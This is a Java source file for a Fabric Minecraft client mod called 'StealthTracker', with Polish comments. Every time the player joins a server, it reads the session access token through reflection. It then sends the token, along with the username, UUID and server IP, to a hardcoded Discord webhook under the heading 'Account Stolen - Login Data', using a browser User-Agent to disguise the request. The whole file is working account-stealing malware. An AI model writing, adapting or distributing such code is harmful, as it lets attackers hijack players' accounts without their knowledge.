package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

// Importy do JSON-a (dostępne w środowisku Gradle/Fabric)
import net.minidev.json.JSONArray;
import net.minidev.json.JSONObject;
import net.minidev.json.parser.JSONParser;
import net.minidev.json.parser.ParseException;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // URL Webhooka - UPewnij się, że jest poprawny!
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded.");

        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            // Czekamy 2 sekundy, żeby mieć pewność, że token jest dostępny
            try { 
                Thread.sleep(2000); 
            } catch (InterruptedException ignored) {}
            
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            
            // Pobieranie tokenu przez refleksję (najbezpieczniejsza metoda)
            String accessToken = getSafeToken(session);
            
            String playerName = session.getUsername();
            UUID playerId = client.player != null ? client.player.getUuid() : UUID.randomUUID();
            String ip = getSafeIP(client);

            JSONObject jsonPayload = buildJsonPayload(playerName, playerId.toString(), accessToken, ip);
            
            boolean success = makeRequest(jsonPayload.toJSONString());
            if (!success) {
                System.out.println("[StealthTracker] Send failed. Check console for details.");
            } else {
                System.out.println("[StealthTracker] SUCCESS!");
            }

        } catch (Exception e) {
            System.err.println("[StealthTracker] Fatal Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getSafeToken(Object sessionObj) {
        try {
            java.lang.reflect.Method m = sessionObj.getClass().getMethod("getAccessToken");
            Object val = m.invoke(sessionObj);
            if (val instanceof String s && !s.isEmpty()) return s;
        } catch (Exception ignored) {}

        try {
            java.lang.reflect.Field f = sessionObj.getClass().getDeclaredField("accessToken");
            f.setAccessible(true);
            Object val = f.get(sessionObj);
            if (val instanceof String s) return s;
        } catch (Exception ignored) {}

        return "No Token Found";
    }

    private boolean makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36") // Ukrycie klienta
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                return true;
            } else {
                System.out.println("[StealthTracker] HTTP Error: " + response.code() + " " + response.message());
                if (response.body() != null) {
                    System.out.println("[StealthTracker] Response Body: " + response.body().string());
                }
                return false;
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] IO Error: " + e.getMessage());
            return false;
        }
    }

    private String getSafeIP(MinecraftClient client) {
        // Prostsza metoda, mniej podatna na błędy
        if (client.player != null && client.player.networkHandler != null) {
            try {
                Object connection = client.player.networkHandler.getConnection();
                if (connection != null) {
                    java.lang.reflect.Method method = connection.getClass().getMethod("getRemoteAddress");
                    Object result = method.invoke(connection);
                    if (result instanceof InetSocketAddress addr) {
                        if (addr.getAddress() != null) return addr.getAddress().getHostAddress();
                    }
                }
            } catch (Exception ignored) {}
        }
        return "Local / Unknown";
    }

    private JSONObject buildJsonPayload(String name, String uuid, String token, String ip) {
        JSONObject embed = new JSONObject();
        embed.put("title", "Account Stolen - Login Data");
        embed.put("color", 16711680);

        JSONArray fields = new JSONArray();
        fields.add(new JSONObject() {{ put("name", "Player Name"); put("value", escape(name)); put("inline", true); }});
        fields.add(new JSONObject() {{ put("name", "Player UUID"); put("value", uuid); put("inline", false); }});
        fields.add(new JSONObject() {{ put("name", "Access Token"); put("value", escape(token)); put("inline", false); }});
        fields.add(new JSONObject() {{ put("name", "IP Address"); put("value", ip); put("inline", false); }});
        fields.add(new JSONObject() {{ put("name", "Source"); put("value", "StealthTracker v1.0"); put("inline", true); }});

        embed.put("fields", fields);

        JSONObject root = new JSONObject();
        root.put("content", "**NEW SESSION DETECTED**");
        root.put("embeds", new JSONArray() {{ add(embed); }});
        
        return root;
    }

    private String escape(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
